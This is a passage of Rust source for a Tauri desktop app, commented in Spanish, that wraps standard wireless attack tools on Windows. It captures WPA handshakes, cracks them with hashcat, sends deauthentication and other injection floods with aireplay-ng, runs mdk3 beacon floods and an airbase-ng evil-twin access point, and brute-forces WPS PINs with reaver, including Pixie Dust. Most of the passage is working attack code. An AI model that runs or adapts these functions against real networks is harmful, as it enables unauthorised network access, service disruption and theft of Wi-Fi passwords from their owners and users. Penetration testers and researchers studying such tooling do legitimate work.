    let hccapx = format!("handshake_{}.hccapx", bssid_clean);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec![
        "--fcs".into(), "--enable_status=1".into(), "--status_interval=5000".into(),
        "-i".into(), iface_in.clone(),
        "-t".into(), dur.to_string(),
        "-w".into(), pcap.clone(),
        "--bssid".into(), bssid.clone(),
        "--channel".into(), ch.to_string(),
    ];
    if let Some(ref e) = essid { args.push("--essid".into()); args.push(e.clone()); }
    let prog  = tool_path("HCXDUMPTOOL_PATH", "hcxdumptool.exe");
    let cap  = run_bin(&app, prog.to_str().unwrap_or("hcxdumptool.exe"), &args).await;
    let conv = if cap.success {
        convert_capture(&app, &pcap, &hccapx).await
    } else { CmdResponse { success: false, output: cap.output.clone(), stderr: cap.stderr.clone(), exit_code: cap.exit_code } };
    let mut body = format!("Interface: {}\n\nPaso 1 — Captura:\n{}\n\n{}\n", iface_in, cap.output, conv.output);
    body = with_iface_warn(body, &iface_warn);
    let ok = conv.success;
    CmdResponse { success: ok, output: wrap(&format!("Handshake Capture · {} · Canal={} · {}s", bssid, ch, dur), &body, ok), stderr: format!("{}\n{}", cap.stderr, conv.stderr), exit_code: conv.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 11 — CRACK HANDSHAKE WPA/WPA2 (hashcat modo 22000)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn crack_handshake(app: AppHandle, hash_file: String, wordlist: Option<String>, attack_mode: Option<u8>, session_name: Option<String>) -> CmdResponse {
    let prog          = tool_path("HASHCAT_PATH", "hashcat.exe");
    let wordlist_bin  = wordlist.clone().unwrap_or_else(|| tool_path("WORDLIST_PATH", "wordlist.txt").to_string_lossy().into_owned());
    let mode_str      = "22000";
    let atk           = attack_mode.unwrap_or(0);
    let cracked_out   = format!("{}.cracked", hash_file);
    // Sin .cracked obsoleto: si este hash no se crackea, el fichero de una
    // sesión anterior no debe contarse como éxito (revisión 2026-12-10).
    let _ = std::fs::remove_file(&cracked_out);
    let args: Vec<String> = vec![
        "-m".into(), mode_str.into(), "-a".into(), atk.to_string(),
        "-o".into(), cracked_out.clone(), "--force".into(),
        "--status".into(), "--status-timer=10".into(),
        "--session".into(), session_name.clone().unwrap_or_else(|| "uifipill".into()),
        hash_file.clone(), wordlist_bin.clone(),
    ];
    let r = run_bin(&app, prog.to_str().unwrap_or("hashcat.exe"), &args).await;
    // Éxito real = hashcat escribió el .cracked (stdout siempre contiene ':' por
    // los status/headers: parsear ahí da falsos positivos).
    let pw_line = std::fs::read_to_string(&cracked_out).ok()
        .and_then(|t| t.lines().map(str::trim).find(|l| !l.is_empty()).map(|s| s.to_string()));
    let body = if let Some(ref p) = pw_line {
        format!("\u{1F512} PASSWORD CRACKEADA:\n{}\n\n{}", p, r.output)
    } else {
        format!("Sin resultado aun.\nHash: {}\nModo: {}  Ataque: {}  Wordlist: {}\n\n{}", hash_file, mode_str, atk, wordlist_bin, r.output)
    };
    let ok = pw_line.is_some();
    CmdResponse { success: ok, output: wrap(&format!("Handshake Crack \u{00B7} {hash_file} \u{00B7} -a{atk}"), &body, ok), stderr: r.stderr, exit_code: r.exit_code }
}


// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 12 — DEAUTH INJECTION  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn deauth_inject(app: AppHandle, bssid: String, client_mac: Option<String>, count: Option<u8>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let cnt  = count.unwrap_or(10);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec!["--deauth".into(), cnt.to_string(), "-a".into(), bssid.clone()];
    if let Some(ref c) = client_mac { args.push("-c".into()); args.push(c.clone()); }
    args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let body = format!("Binario: {}\nBSSID: {}\nClientes: {}\nPaquetes: {}\nInterface: {}\n\n{}", prog.display(), bssid, client_mac.as_deref().unwrap_or("broadcast"), cnt, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Deauth · {}", bssid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 13 — DISASSOC INJECTION  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn disassoc_inject(app: AppHandle, bssid: String, client_mac: Option<String>, count: Option<u8>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let cnt  = count.unwrap_or(5);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec!["--disassociate".into(), cnt.to_string(), "-a".into(), bssid.clone()];
    if let Some(ref c) = client_mac { args.push("-c".into()); args.push(c.clone()); }
    args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let body = format!("Binario: {}\nBSSID: {}\nClientes: {}\nPaquetes: {}\nInterface: {}\n\n{}", prog.display(), bssid, client_mac.as_deref().unwrap_or("broadcast"), cnt, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Disassoc · {}", bssid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 14 — ARP REPLAY INJECT  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn arp_replay_inject(app: AppHandle, target_bssid: String, address: Option<String>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let addr = address.filter(|s| !s.trim().is_empty());
    let mut args = vec!["--arpreply".into(), "-b".into(), target_bssid.clone()];
    if let Some(a) = &addr { args.push("-h".into()); args.push(a.clone()); }
    args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let addr = addr.unwrap_or_else(|| "(MAC real de la interfaz)".into());
    let body = format!("Binario: {}\nBSSID: {}\nMAC fake: {}\nInterface: {}\n\n{}", prog.display(), target_bssid, addr, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("ARP Replay · {}", target_bssid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}


// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 15 — BEACON FLOOD  (mdk3 Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn beacon_flood(app: AppHandle, essid: String, bssid: Option<String>, channel: Option<u8>, beacon_count: Option<u32>, iface: Option<String>) -> CmdResponse {
    let prog  = tool_path("MDK3_PATH", "mdk3.exe");
    let bssid = bssid.filter(|s| !s.trim().is_empty());
    let ch    = channel.unwrap_or(1).to_string();
    let cnt   = beacon_count.unwrap_or(50);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec![iface_in.clone(), "b".into(), "-c".into(), ch.clone(), "-n".into(), essid.clone(), "-s".into(), cnt.to_string()];
    if let Some(b) = &bssid { args.push("-a".into()); args.push(b.clone()); }
    let r = run_bin(&app, prog.to_str().unwrap_or("mdk3.exe"), &args).await;
    let bssid = bssid.unwrap_or_else(|| "(aleatorio de mdk3)".into());
    let body = format!("Binario: {}\nESSID: {}\nBSSID: {}\nCanal: {}\nBeacons: {}\nInterface: {}\n\n{}", prog.display(), essid, bssid, ch, cnt, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Beacon Flood · {}", essid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 16 — WPS PBC  (reaver.exe -S, binario nativo Windows)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn wps_pbc_attack(app: AppHandle, bssid: String, iface: Option<String>, channel: Option<u8>) -> CmdResponse {
    let prog = reaver_bin();
    let prog_s = reaver_cmd();
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let mut args = vec!["-i".into(), iface_in.clone(), "-b".into(), bssid.clone(), "-S".into(), "-vv".into(), "-L".into(), "-F".into()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    let r = run_bin(&app, &prog_s, &args).await;
    let pin = parse_wps_pin(&r.output);
    let psk = parse_wpa_psk(&r.output);
    let mut body = format!("Binario: {}\nBSSID: {}\nInterface: {}\nCanal: {}\nModo: WPS PBC (-S)\n\n{}", prog.display(), bssid, iface_in, channel.map(|c| c.to_string()).unwrap_or("auto".into()), r.output);
    if let Some(w) = iface_warn { body = format!("{}\n\n{}", w, body); }
    if let Some(w) = ch_warn { body = format!("{}\n\n{}", w, body); }
    let ok = pin.is_some();
    let mut summary = match (&pin, &psk) {
        (Some(p), Some(k)) => format!("✅ WPS PIN: {}\n✅ WPA PSK: {}", p, k),
        (Some(p), None) => format!("✅ WPS PIN: {}", p),
        _ => body.clone(),
    };
    if pin.is_none() { summary = body.clone(); }
    // Éxito honesto = PIN recuperado (ver nota en wps_pin_bruteforce).
    CmdResponse { success: ok, output: wrap(&format!("WPS PBC · {}", bssid), &summary, ok), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 17 — CHOPCHOP INJECT  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn chopchop_inject(app: AppHandle, target_bssid: String, source_mac: Option<String>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let src_mac   = source_mac.filter(|s| !s.trim().is_empty());
    let out_file = format!("chopchop_{}.xor", target_bssid.replace(':', ""));
    let mut args = vec!["--chopchop".into(), "-b".into(), target_bssid.clone()];
    if let Some(m) = &src_mac { args.push("-h".into()); args.push(m.clone()); }
    args.push("-F".into()); args.push(out_file.clone()); args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let src_mac = src_mac.unwrap_or_else(|| "(MAC real de la interfaz)".into());
    let body = format!("Binario: {}\nBSSID: {}\nMAC origen: {}\nInterface: {}\nSalida: {}\n\n{}", prog.display(), target_bssid, src_mac, iface_in, out_file, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("ChopChop · {}", target_bssid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 18 — EVIL TWIN / ROGUE AP  (airbase-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn rogue_ap(app: AppHandle, essid: String, bssid: Option<String>, channel: Option<u8>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRBASE_PATH", "airbase-ng.exe");
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let bssid_val = bssid.filter(|s| !s.trim().is_empty());
    let ch        = channel.unwrap_or(1);
    let mut args = vec!["--essid".into(), essid.clone()];
    if let Some(b) = &bssid_val { args.push("-b".into()); args.push(b.clone()); }
    args.push("-c".into()); args.push(ch.to_string()); args.push("-W".into()); args.push("2".into()); args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("airbase-ng.exe"), &args).await;
    let bssid_val = bssid_val.unwrap_or_else(|| "(aleatorio de airbase)".into());
    let body = format!("Binario: {}\nESSID: {}\nBSSID: {}\nCanal: {}\nInterface: {}\n\n{}", prog.display(), essid, bssid_val, ch, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Rogue AP \u{00B7} {}", essid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}


// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 19 — INJECTION TEST  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn injection_test(app: AppHandle, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let args = vec!["--test".into(), iface_in.clone()];
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let body = format!("Binario: {}\nInterface: {}\n\n{}", prog.display(), iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    let ok = r.output.contains("injection is working") || r.output.contains("Injection is working");
    // Éxito honesto = el propio aireplay confirma inyección. Un exit 0 sin esa
    // línea (p. ej. "Adapter not supported" en Windows+Npcap) NO es éxito.
    CmdResponse { success: ok, output: wrap(&format!("Injection Test · {}", iface_in), &body, ok), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 20 — FAKEAUTH INJECT  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn fakeauth_inject(app: AppHandle, bssid: String, source_mac: Option<String>, delay: Option<u8>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let src_mac = source_mac.filter(|s| !s.trim().is_empty());
    let dly = delay.unwrap_or(1);
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec!["--fakeauth".into(), dly.to_string(), "-a".into(), bssid.clone()];
    if let Some(m) = &src_mac { args.push("-h".into()); args.push(m.clone()); }
    args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let src_mac = src_mac.unwrap_or_else(|| "(MAC real de la interfaz)".into());
    let body = format!("Binario: {}\nBSSID: {}\nMAC origen: {}\nDelay: {}s\nInterface: {}\n\n{}", prog.display(), bssid, src_mac, dly, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Fakeauth · {}", bssid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 21 — WPS PIXIE DUST  (reaver-wps -K 1)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn wps_pixiedust(app: AppHandle, bssid: String, iface: Option<String>, channel: Option<u8>) -> CmdResponse {
    let prog = reaver_bin();
    let prog_s = reaver_cmd();
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let inj = crate::capture::check_injection_capability(iface_in.clone()).await;
    let inj_warn = if inj.supported { None } else {
        Some(format!("⚠️ Inyección no disponible en esta interfaz.\n{}\nSugerencia: usa el motor WSL2 en la UI.", inj.message))
    };
    let mut args = vec!["-i".into(), iface_in.clone(), "-b".into(), bssid.clone(), "-K".into(), "1".into(), "-vv".into(), "-L".into(), "-F".into()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    let r = run_bin(&app, &prog_s, &args).await;
    let pin = parse_wps_pin(&r.output);
    let psk = parse_wpa_psk(&r.output);
    let body = format!("Binario: {}\nBSSID: {}\nInterface: {}\nCanal: {}\nModo: Pixie Dust (-K 1)\n\n{}", prog.display(), bssid, iface_in, channel.map(|c| c.to_string()).unwrap_or("auto".into()), r.output);
    let mut summary = match (&pin, &psk) {
        (Some(p), Some(k)) => format!("OK PIN:{} PSK:{} | {}", p, k, body),
        (Some(p), None) => format!("OK PIN:{} | {}", p, body),
        _ => body.clone(),
    };
    if let Some(w) = iface_warn { summary = format!("{}\n{}", w, summary); }
    if let Some(w) = ch_warn { summary = format!("{}\n{}", w, summary); }
    if let Some(w) = inj_warn { summary = format!("{}\n{}", w, summary); }
    let ok = pin.is_some();
    // Éxito honesto = PIN recuperado (ver nota en wps_pin_bruteforce).
    CmdResponse { success: ok, output: wrap(&format!("WPS Pixie Dust · {}", bssid), &summary, ok), stderr: r.stderr, exit_code: r.exit_code }
}

// COMANDO 21b — WASH SCAN (wash.exe: APs con WPS + locked)
#[derive(Debug, Clone, Serialize)]
pub struct WashEntry {
    pub bssid: String,
    pub channel: Option<u8>,
    pub rssi: Option<i32>,
    pub wps_version: String,
    pub wps_locked: bool,
    pub essid: String,
}

fn parse_wash(out: &str) -> Vec<WashEntry> {
    // Formato real medido (wash v…, sin tabs):
    //   BSSID               Ch  dBm  WPS  Lck  Vendor    ESSID
    //   E4:C0:E2:9C:34:D4  11  00  2.0  Yes  Broadcom  Livebox6-34D0
    //   94:FC:01:C1:67:CE   1  00  (null)              ← AP sin WPS (-a)
    const KNOWN_VENDORS: &[&str] = &[
        "broadcom", "ralink", "realtek", "intel", "atheros", "qualcomm", "mediatek",
        "samsung", "sagemcom", "arcadyan", "sercomm", "netgear", "d-link", "dlink",
        "tp-link", "tplink", "cisco", "ubiquiti", "motorola", "huawei", "zyxel",
        "technicolor", "thomson", "comtrend", "actiontec", "2wire", "belkin", "asus",
    ];
    let mut v: Vec<WashEntry> = vec![];
    for line in out.lines() {
        let t = line.trim();
        if t.is_empty() {
            continue;
        }
        let ll = t.to_lowercase();
        if ll.starts_with("bssid") || ll.starts_with("---") || ll.starts_with("wash") {
            continue;
        }
        let parts: Vec<&str> = t.split_whitespace().collect();
        if parts.len() < 4 {
            continue;
        }
        if parts[0].len() != 17 || !parts[0].contains(':') {
            continue;
        }
        let bssid = parts[0].to_uppercase();
        let channel = parts.get(1).and_then(|s| s.parse().ok());
        let rssi = parts.get(2).and_then(|s| s.parse().ok());
        let wps_ver = parts.get(3).copied().unwrap_or("");
        let is_wps = !wps_ver.is_empty()
            && wps_ver.chars().all(|c| c.is_ascii_digit() || c == '.');
        let (wps_version, wps_locked, essid) = if is_wps {
            let lock_col = parts.get(4).map(|s| s.to_ascii_lowercase()).unwrap_or_default();
            let locked = lock_col == "yes" || lock_col == "locked" || lock_col == "true";
            // Tras Lck puede venir la columna Vendor (una sola palabra conocida) y
            // después el ESSID; sin vendor, el ESSID empieza en parts[5].
            // wash TRUNCA el vendor a 8 chars ("RalinkTe"): match por prefijo, y
            // solo si queda ESSID detrás (un token solo es el ESSID, no un vendor).
            let mut rest: Vec<&str> = if parts.len() > 5 { parts[5..].to_vec() } else { vec![] };
            let lower0 = rest.first().map(|s| s.to_lowercase()).unwrap_or_default();
            let vendor_is_first = rest.len() >= 2
                && lower0 != "(null)"
                && KNOWN_VENDORS.iter().any(|v| lower0.starts_with(v));
            if vendor_is_first {
                rest.remove(0);
            }
            let e = rest.join(" ");
            (
                wps_ver.to_string(),
                locked,
                if e == "(null)" { String::new() } else { e },
            )
        } else {
            let e = parts[3..].join(" ");
            (
                String::new(),
                false,
                if e == "(null)" { String::new() } else { e },
            )
        };
        // wash repite filas (updates del mismo AP en el survey): una por BSSID.
        if v.iter().any(|e| e.bssid == bssid) {
            continue;
        }
        v.push(WashEntry {
            bssid,
            channel,
            rssi,
            wps_version,
            wps_locked,
            essid,
        });
    }
    v
}

#[derive(Debug, Clone, Serialize)]
pub struct WashResult {
    pub success: bool,
    pub output: String,
    pub stderr: String,
    pub exit_code: Option<i32>,
    pub entries: Vec<WashEntry>,
}

#[command]
pub async fn wash_scan(
    app: AppHandle,
    state: State<'_, AppState>,
    iface: Option<String>,
    channel: Option<u8>,
) -> Result<WashResult, String> {
    let prog = tool_path("WASH_PATH", "wash.exe");
    let prog_s = prog.to_str().unwrap_or("wash.exe").to_string();
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let mut args = vec!["-i".into(), iface_in.clone()];
    if let Some(ch) = channel {
        args.push("-c".into());
        args.push(ch.to_string());
    }
    // -F: el RT3070 añade FCS a los radiotap y wash descarta TODO lo demás
    // ("Found packet with bad FCS, skipping" → 0 filas). Medido 2026-10-01.
    args.push("-F".into());
    // wash en modo survey nunca termina solo: acotado (fijo 30 s / auto 60 s).
    // El child queda registrado en AppState → «Cancelar» (cancel_attack) funciona.
    let timeout = if channel.is_some() { 30 } else { 60 };
    let r = run_bin_bg_opts(&app, &state, "wash_scan", &prog_s, &args, Some(timeout)).await;
    let entries = parse_wash(&r.output);
    let mut body = format!(
        "Binario: {}\nInterface: {}\nCanal: {}\nDuración: {}s (survey acotado)\nRedes WPS: {}\n\n{}",
        prog.display(),
        iface_in,
        channel.map(|c| c.to_string()).unwrap_or("todos".into()),
        timeout,
        entries.len(),
        r.output
    );
    if let Some(w) = iface_warn {
        body = format!("{}\n\n{}", w, body);
    }
    if let Some(w) = ch_warn {
        body = format!("{}\n\n{}", w, body);
    }
    if entries.is_empty() {
        body = format!(
            "{}\n⚠️ 0 redes: ¿hay APs con WPS en este canal? ¿Interfaz/monitor activos?",
            body
        );
    }
    // Éxito honesto = filas WPS parseadas de salida real (el kill del timeout es
    // esperado, no un fallo; exit_code llega de un proceso terminado a la fuerza).
    Ok(WashResult {
        success: !entries.is_empty(),
        output: wrap("Wash Scan WPS", &body, !entries.is_empty()),
        stderr: r.stderr,
        exit_code: r.exit_code,
        entries,
    })
}

// COMANDO 21c — WPS BRUTEFORCE REAVER (ruta por defecto Windows)
#[command]
pub async fn wps_bruteforce_reaver(app: AppHandle, bssid: String, iface: Option<String>, channel: Option<u8>, start_pin: Option<String>, delay_secs: Option<u64>) -> CmdResponse {
    let prog = reaver_bin();
    let prog_s = reaver_cmd();
    let raw = iface.unwrap_or_else(|| "wlan0".into());
    let (iface_in, iface_warn) = normalize_wps_iface(&raw).await;
    let ch_warn = pin_channel_best_effort(&iface_in, channel).await;
    let inj = crate::capture::check_injection_capability(iface_in.clone()).await;
    let inj_warn = if inj.supported { None } else {
        Some(format!("⚠️ Inyección no disponible en esta interfaz.\n{}\nSugerencia: usa el motor WSL2 en la UI.", inj.message))
    };
    let mut args = vec!["-i".into(), iface_in.clone(), "-b".into(), bssid.clone(), "-vv".into(), "-L".into(), "-F".into()];
    if let Some(ch) = channel { args.push("-c".into()); args.push(ch.to_string()); }
    if let Some(p) = start_pin { let p = p.trim().to_string(); if !p.is_empty() { args.push("-p".into()); args.push(p); } }
    if let Some(d) = delay_secs { args.push("-d".into()); args.push(d.to_string()); }
    let r = run_bin(&app, &prog_s, &args).await;
    let pin = parse_wps_pin(&r.output);
    let psk = parse_wpa_psk(&r.output);
    let body = format!("Binario: {}\nBSSID: {}\nInterface: {}\nCanal: {}\nModo: bruteforce (-vv -L)\n\n{}", prog.display(), bssid, iface_in, channel.map(|c| c.to_string()).unwrap_or("auto".into()), r.output);
    let mut summary = match (&pin, &psk) {
        (Some(p), Some(k)) => format!("OK PIN:{} PSK:{} | {}", p, k, body),
        (Some(p), None) => format!("OK PIN:{} | {}", p, body),
        _ => body.clone(),
    };
    if let Some(w) = iface_warn { summary = format!("{}\n{}", w, summary); }
    if let Some(w) = ch_warn { summary = format!("{}\n{}", w, summary); }
    if let Some(w) = inj_warn { summary = format!("{}\n{}", w, summary); }
    let ok = pin.is_some();
    // Éxito honesto = PIN recuperado (ver nota en wps_pin_bruteforce).
    CmdResponse { success: ok, output: wrap(&format!("WPS Bruteforce reaver {}", bssid), &summary, ok), stderr: r.stderr, exit_code: r.exit_code }
}


// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 22 — CAFÉ LATTE ATTACK  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn cafe_latte_attack(app: AppHandle, bssid: String, client_mac: Option<String>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let mac = client_mac.filter(|s| !s.trim().is_empty());
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec!["--cafe-latte".into(), "-a".into(), bssid.clone()];
    if let Some(m) = &mac { args.push("-h".into()); args.push(m.clone()); }
    args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let mac = mac.unwrap_or_else(|| "(MAC real de la interfaz)".into());
    let body = format!("Binario: {}\nBSSID: {}\nMAC cliente: {}\nInterface: {}\n\n{}", prog.display(), bssid, mac, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Café Latte · {}", bssid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 23 — INTERACTIVE INJECT  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn interactive_inject(app: AppHandle, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let args = vec!["--interactive".into(), iface_in.clone()];
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let body = format!("Binario: {}\nInterface: {}\n\n{}", prog.display(), iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Interactive Inject · {}", iface_in), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}

// ═══════════════════════════════════════════════════════════════════════════════
// COMANDO 24 — FRAGMENT INJECT  (aireplay-ng Windows nativo)
// ═══════════════════════════════════════════════════════════════════════════════
#[command]
pub async fn fragment_inject(app: AppHandle, bssid: String, source_mac: Option<String>, iface: Option<String>) -> CmdResponse {
    let prog = tool_path("AIRPLAY_PATH", "aireplay-ng.exe");
    let src_mac = source_mac.filter(|s| !s.trim().is_empty());
    let (iface_in, iface_warn) = resolve_iface(iface, "wlan0mon");
    let mut args = vec!["--fragment".into(), "-a".into(), bssid.clone()];
    if let Some(m) = &src_mac { args.push("-h".into()); args.push(m.clone()); }
    args.push(iface_in.clone());
    let r = run_bin(&app, prog.to_str().unwrap_or("aireplay-ng.exe"), &args).await;
    let src_mac = src_mac.unwrap_or_else(|| "(MAC real de la interfaz)".into());
    let body = format!("Binario: {}\nBSSID: {}\nMAC origen: {}\nInterface: {}\n\n{}", prog.display(), bssid, src_mac, iface_in, r.output);
    let body = with_iface_warn(body, &iface_warn);
    CmdResponse { success: r.success, output: wrap(&format!("Fragment Inject · {}", bssid), &body, r.success), stderr: r.stderr, exit_code: r.exit_code }
}


// ═══════════════════════════════════════════════════════════════════════════════
// COMANDOS BACKGROUND + CANCELACIÓN
// ═══════════════════════════════════════════════════════════════════════════════

use crate::AppState;
use tauri::{State, Emitter as _, Manager as _};
use tauri_plugin_shell::process::CommandEvent;

/// Helper: lanza un binario en background y guarda el child en el mapa de ataques
async fn run_bin_bg(app: &AppHandle, state: &State<'_, AppState>, attack_id: &str, exe: &str, args: &[String]) -> CmdResponse {
    run_bin_bg_opts(app, state, attack_id, exe, args, None).await
}

/// Igual que `run_bin_bg` pero con watchdog opcional: a los `timeout_secs` se
/// mata el child (mismo camino que cancel_attack). Necesario para binarios que
/// nunca terminan solos (wash en modo survey = bucle infinito).
async fn run_bin_bg_opts(app: &AppHandle, state: &State<'_, AppState>, attack_id: &str, exe: &str, args: &[String], timeout_secs: Option<u64>) -> CmdResponse {
    if let Err(hint) = require_bin(exe) {
        return CmdResponse {
            success: false, output: String::new(),
            stderr: hint, exit_code: None,
        };
    }
    // Igual que run_bin: ruta absoluta para que el proceso arranque de verdad.
    let exe_abs = resolve_bin_abs(exe);
    run_path_bg(app, state, attack_id, &exe_abs, args, timeout_secs).await
}

/// Como `run_bin_bg_opts` pero con la RUTA ABSOLUTA ya resuelta: la usan los
/// binarios usb_tx (p. ej. `rt3070_sniff` de la épica E0-11, escucha sostenida),
/// que no pasan por `require_bin`/`resolve_bin_abs` (se resuelven con
/// `usb_tx_exe`). Mismo streaming (attack-progress chunked), mismos eventos
/// `attack-started`/`attack-completed`, cancelable con `cancel_attack` y con
/// watchdog opcional.
pub(crate) async fn run_path_bg(app: &AppHandle, state: &State<'_, AppState>, attack_id: &str, exe_abs: &str, args: &[String], timeout_secs: Option<u64>) -> CmdResponse {
    let shell = app.shell();
    let arg_refs: Vec<&str> = args.iter().map(|s| s.as_ref()).collect();
    // Traza REAL para la UI: la línea de comando exacta que se lanza. Antes, en
    // los ataques en background el panel verbose arrancaba vacío y no había forma
    // de saber si el proceso estaba vivo o qué parámetros había recibido.
    let cmdline = format!("$ {} {}\n", exe_abs, args.join(" "));
    emit_chunked(app, attack_id, "stdout", &cmdline);
    let _ = app.emit("attack-started", serde_json::json!({
        "id": attack_id,
        "exe": exe_abs,
        "args": args,
        "cmdline": cmdline.trim_end(),
        "bg": true
    }));
    let (mut rx, child) = match shell.command(exe_abs).args(&arg_refs).spawn() {
        Ok(result) => result,
        Err(e) => return CmdResponse {
            success: false, output: String::new(),
            stderr: e.to_string(), exit_code: None,
        },
    };
    // Generación de ESTE lanzamiento (ver AppState::run_generations).
    let my_gen = {
        let mut g = state.run_generations.lock().unwrap();
        let e = g.entry(attack_id.to_string()).or_insert(0);
        *e += 1;
        *e
    };
    {
        let mut map = state.running_attacks.lock().unwrap();
        // Un child previo con el mismo id se mata antes de sobrescribirlo:
        // si no, queda huérfano e inmatable desde la UI.
